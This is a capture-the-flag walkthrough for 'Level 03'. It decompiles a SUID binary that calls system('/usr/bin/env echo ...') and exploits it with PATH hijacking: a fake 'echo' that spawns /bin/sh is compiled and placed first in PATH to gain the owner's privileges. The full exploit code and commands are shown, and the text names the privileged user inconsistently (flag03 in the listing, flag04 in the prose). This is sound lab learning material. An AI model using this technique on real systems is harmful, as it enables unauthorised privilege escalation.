# Level 03

### Enumeration
We started the challenge by enumerating the current directory.
By doing so, we see that we have a binary file with SUID bit set : 
`-rwsr-sr-x 1 flag03 level03 8627 Mar  5  2016 level03`
This means that we can temporarily have the file creator privilege.

### Binary reverse
So how can we do to exploit this binary ?
First we try running the following commands in order to have first clues
on what the program uses : `strings`, `nm`, `strace`.
We see that the program is using the `system` command and the `setresuid` and `setresgid`
which is very interesting.
We can assume that the program is setting privileges before running the `system` command.
Let's verify if our assumptions are correct by running `ghidra` `radare2` and by doing so
we get this potential translated code :
```c
int main(int argc,char **argv,char **envp)

{
  __gid_t __rgid;
  __uid_t __ruid;
  int iVar1;
  gid_t gid;
  uid_t uid;
  
  __rgid = getegid();
  __ruid = geteuid();
  setresgid(__rgid,__rgid,__rgid);
  setresuid(__ruid,__ruid,__ruid);
  iVar1 = system("/usr/bin/env echo Exploit me");
  return iVar1;
}
```

### Exploit
Now that we know what the program is doing, let's focus on this particular
function call `system("/usr/bin/env echo Exploit me")`.
How can we exploit that ? We know that the system program is going to copy
our environment, and one particular attack can be to spoof the `echo`.
First, we write a C program that allows us to open a shell 
```c
#include <unistd.h>

int main() {
	execl("/bin/sh", "sh", "-i", NULL);
	return 0;
}
```
We compile it `gcc -o echo echo.c` and place it in `/tmp/bin` directoy.
Then we update the `PATH` variable to add our newly created directory `export PATH=/tmp/bin:$PATH`.
It is really important that the `/tmp/bin` directory is being placed first while re-exporting the `PATH`
Because the `system` command will be ran with the user that has created this binary, (**flag04**), our
`echo` binary will be ran with escalated privileges.
Now, we run the `level03` binary and `whoami` and voilà.


### Resources
[DogBolt](https://dogbolt.org)
